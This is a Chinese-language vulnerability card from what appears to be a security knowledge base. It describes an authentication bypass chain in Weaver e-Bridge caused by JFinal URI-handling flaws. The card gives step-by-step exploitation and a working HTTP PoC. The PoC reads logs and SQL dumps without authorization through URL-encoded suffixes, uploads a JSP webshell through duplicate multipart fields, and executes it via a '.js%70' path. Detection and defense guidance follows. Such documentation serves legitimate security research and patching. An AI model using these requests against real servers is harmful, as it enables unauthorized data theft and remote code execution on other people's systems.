---
id: web-generic-auth-weaver-ebridge-jfinal-uri-dot-urlencode-file-read
title: 泛微云桥 e-Bridge（JFinalFilter）授权绕过：URI 含 '.' 跳过 ActionHandler 过滤链 + GlobalHandler 后缀黑名单 URL 编码绕过，未授权读取 log/sql 并触达 /wxclient 上传接口
type: scenario
domain: web
path: web/generic/auth
technique: weaver-ebridge-jfinal-uri-dot-urlencode-auth-bypass
tags:
- web
- java
- jfinal
- weaver
- ebridge
- auth-bypass
- url-encoding
- file-read
cve: []
severity: high
confidence: high
affected_versions: 泛微云桥 20240725（原文测试版本，已安装 2023/2024 补丁）
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: verifier-V1030
  verified_at: '2026-12-10T06:29:59+08:00'
  notes: 已对照原文核对：JFinalFilter 处理链、ActionHandler 含点(indexOf(46)==-1)跳过路由/拦截器、GlobalHandler 以原始 URI 判 .log/.sql/.db 可编码绕过、OutSysProxyHandler proxy.xml 的 view/excludes、GlobalInterceptor 的 /wxclient 等前缀白名单、/wxclient/app/maw/fileUpload→fileUploadForCowork→getFile→getWxBaseFile 双同名 multipart 覆盖删除、/202502/LU/1.js%70 执行及后台 sysInfo.filerealpath 改路径变体均与原文一致。已修正一处 needout 极性错误：原文 proxy.xml 注释 needout 为“需要登录外部系统才可以访问”，卡内原写“无需登录外部系统”，现改为按图描述各分组并由 isUnNeedOutSysUserURL 处理免登录分支。图片抽读 11/40（04/20-24/27/32/33/36/40），确认端点与回显。affected_versions 保留“泛微云桥 20240725（原文测试版本，已装 2023/2024 补丁）”：原文标题明确称 20240725 存在该漏洞且正文给出该版本，非纯环境猜测。PoC 未实机复跑
url: /docs/web/generic/auth/web-generic-auth-weaver-ebridge-jfinal-uri-dot-urlencode-file-read/
draft: false
kb_aliases:
- 泛微云桥 未授权访问
- e-Bridge JFinalFilter 绕过
- GlobalHandler 后缀黑名单绕过
- ActionHandler 含点跳过拦截器
- wxclient 白名单未授权
- fileUploadForCowork/fileUpload
---

## 一句话结论

泛微云桥 e-Bridge 的认证由 JFinal 的 Handler/Interceptor 链承担，但 `ActionHandler.handle` 只在 URI 不含 `.` 时才执行路由与拦截器（含点直接当静态资源放行），`GlobalHandler` 又直接用未规范化的原始 URI 判 `.log/.sql/.db` 后缀，两处差异叠加使 `GET /log/weixin.lo%67.2025-02-08`、`GET /data/mysql/*.sq%6c` 未授权可读；同一套链上 `GlobalInterceptor` 的 `/wxclient` 等前缀白名单又让 `/wxclient/app/maw/fileUpload` 免认证可达，接同名 multipart 覆盖删除即可上传 JSP 并以 `.js%70` 执行。

## 原理

- **处理链结构**：`web.xml` 配置 `com.jfinal.core.JFinalFilter`；`WxJFinalConfig` 注册处理器 `ContextPathHandler → GlobalHandler → OutSysProxyHandler → DruidStatViewHandler`，再进入 `ActionHandler`，最后执行拦截器 `SessionInViewInterceptor → GlobalInterceptor → IocInterceptor → ShiroInterceptor …`。认证只发生在后半段。
- **ActionHandler 的"含点放行"**：其 `handle(String target, …)` 源码为 `if (target.indexOf('.') == -1) { …路由/拦截器… }`。即只要 URI 含 `.`（如 `.log`、`.sql`、`.jsp`），就不取 `actionMapping`、不执行后续拦截器，直接交给静态资源处理——这是未授权读取静态敏感文件与直接访问上传脚本的根因。
- **GlobalHandler 的后缀黑名单可编码绕过**：GlobalHandler 拦截 `.log/.sql/.db` 等后缀，但 target 取自 `request.getRequestURI()`，未做 URL 解码/规范化；把后缀写成 `%6c`（l）、`%67`（g）等编码形式即可绕过字符串判断，而服务器落盘/返回时按解码后的文件名处理。
- **OutSysProxyHandler 的 proxy.xml**：`<view>` 中 `*.jsp`、`/weaver/*`、`/mobile/plugin/*`、`/mobilemode/*` 被拦截，`<excludes>` 中 `/`、`/login.do`、`/*`、`/druid/*` 放行；其判断同样基于未规范化 URI，可 URL 编码绕过。proxy.xml 还解析出 `download`/`unneedout`/`needLoginEc`/`exedownload`/`needout` 等分组（`needout` 约 30 项），代码中另有 `isNeedOutSysUserURL`/`isUnNeedOutSysUserURL` 分支处理外部系统免登录访问。
- **GlobalInterceptor 白名单**：`ai.getActionKey()` 等于 `/file/fileNoLogin` 或以 `/wxapi`、`/wxjsapi`、`/wxclient`、`/wxthirdapi` 开头时不校验权限；控制器类/方法带 `ClearInterceptor` 注解也直接放行。`/wxclient/app/maw/fileUpload`（→ `fileUploadForCowork/fileUpload` → `getFile` → `getWxBaseFile`）因此未授权可达，写入与 `isSafeFile` 删除绕过的细节见同名 multipart 覆盖卡。
- **上传后的执行**：上传目录在 Web 根下（或后台 `/main/base/sysInfo/save` 将 `sysInfo.filerealpath` 改为 `C:\ebridge\tomcat\webapps\ROOT`）时，`.jsp` 被静态放行后用 `.js%70` 这类编码后缀访问即触发 JSP 引擎执行。
- 成立本质：**认证与路由基于"原始、未规范化 URI"做字符串判断，而静态资源服务与 Servlet 映射使用解码后的路径**，两套解析结果不一致即可旁路。

## 触发条件

- 目标为泛微云桥 e-Bridge（原文版本 20240725，已装 2023/2024 补丁），JFinalFilter 链未修复；
- `ActionHandler` 对含 `.` 的 URI 仍直接放行静态资源、`GlobalHandler` 仍以原始 URI 判敏感后缀；
- 上传接口所在前缀（`/wxclient` 等）仍在 `GlobalInterceptor` 白名单内；
- 读取目标（日志、SQL 导出）位于 Web 根可访问目录；上传目录位于 Web 根且允许脚本被解析（或可先经后台改上传路径）。

## 利用步骤

1. 未授权读日志：`GET /log/weixin.lo%67.2025-02-08`（`.log` 的 l 编码），返回完整应用日志与内部报错堆栈。
2. 未授权读数据库导出：`GET /data/mysql/202005131808_wx_core_runtimemsg_insert.sq%6c`，返回 SQL 语句内容（可用于进一步拖库/信息收集）。
3. 未授权上传：向 `/wxclient/app/maw/fileUpload` 发送含两个同名 `meetingFile` 部件的 multipart（内容为 JSP），落盘为 `/202502/LU/1.jsp`；删除绕过机制见 web-generic-file-upload-weaver-ebridge-multipart-name-overwrite-jsp。
4. 访问 `GET /202502/LU/1.js%70`，URL 编码后缀绕过 `.jsp` 拦截并执行 JSP（原文返回 `1111`，命令执行）。
5. 有一条需登录后台的变体路径：`POST /main/base/sysInfo/save` 把 `sysInfo.filerealpath` 改为 `C:\ebridge\tomcat\webapps\ROOT`，再经 `/main/portal/uploadCoverOrBanner` 或 `/main/wxpublic/message/saveImageMsgFodders` 上传（同样用双同名文件部件绕过 `isSafeFile` 删除）。

## PoC

```http
GET /log/weixin.lo%67.2025-02-08 HTTP/1.1
Host: target:8088

GET /data/mysql/202005131808_wx_core_runtimemsg_insert.sq%6c HTTP/1.1
Host: target:8088

POST /wxclient/app/maw/fileUpload HTTP/1.1
Host: target:8088
Content-Type: multipart/form-data; boundary=----b

------b
Content-Disposition: form-data; name="meetingFile"; filename="1.jsp"
Content-Type: application/text

<%=1111 %>
------b
Content-Disposition: form-data; name="meetingFile"; filename="1.jsp"
Content-Type: application/text

<%=1111 %>
------b--

# 随后 GET /202502/LU/1.js%70 → 200 执行
```

## 变体与关联

- 上传删除绕过基数：web-generic-file-upload-weaver-ebridge-multipart-name-overwrite-jsp（同名 multipart 字段覆盖 O'Reilly `files` 哈希表，使 `isSafeFile` 检查到的是图片对象；本卡补充 20240725 的三个上传入口与未授权路径）。
- 后缀编码执行：web-java-framework-jfinal-denyaccessjsp-url-encoding-bypass（`%6a%73%70` 等编码后缀绕过 JFinal `denyAccessJsp` 字符串判断、容器解码后仍交 JSP 引擎），本卡 `.js%70` 是同一容器/框架解析差异的复用。
- 同类通用模式：框架把"URI 含点即视为静态资源"作为性能优化、敏感文件又放在 Web 根下时，任何未规范化的后缀判断都可被 URL 编码绕过；检查清单应包含 `%2e`、`%6c`、`%67` 等编码后缀与分号路径参数。
- 文章"其他漏洞"（未单独建卡）：`OutSysProxyHandler` 的 `GET /goModule.do?uri=http://...` 开放重定向；后台 ueditor `loadUEController?action=catchimage&source[]=...` SSRF；后台 `DirectoryBroswerController.getDirectories?directory=C:/` 目录浏览。均为后台或低危原语，未构成独立完整利用链。

## 检测与防御

- 统一 URI 规范化：进入 Handler/Interceptor 前解码并规范化一次，后缀判断、白名单匹配与路由均使用同一结果；拒绝含编码字符的静态资源请求。
- `ActionHandler` 对"含点放行"增加扩展名白名单（仅静态资源类型）；敏感目录（log、data/mysql）移出 Web 根，改由鉴权 Servlet/下载接口输出。
- 认证不依赖前缀白名单；`/wxclient`、`/wxapi` 等仅放行明确的最小接口集并对上传接口单独鉴权；上传目录禁用脚本解析。
- 检测：访问日志中出现 `%6c/%67/%2e` 等编码后缀命中 `.log/.sql/.jsp`；`/wxclient/app/maw/fileUpload` 等接口被无会话调用；`/log/`、`/data/mysql/` 返回 200；上传目录出现脚本文件。
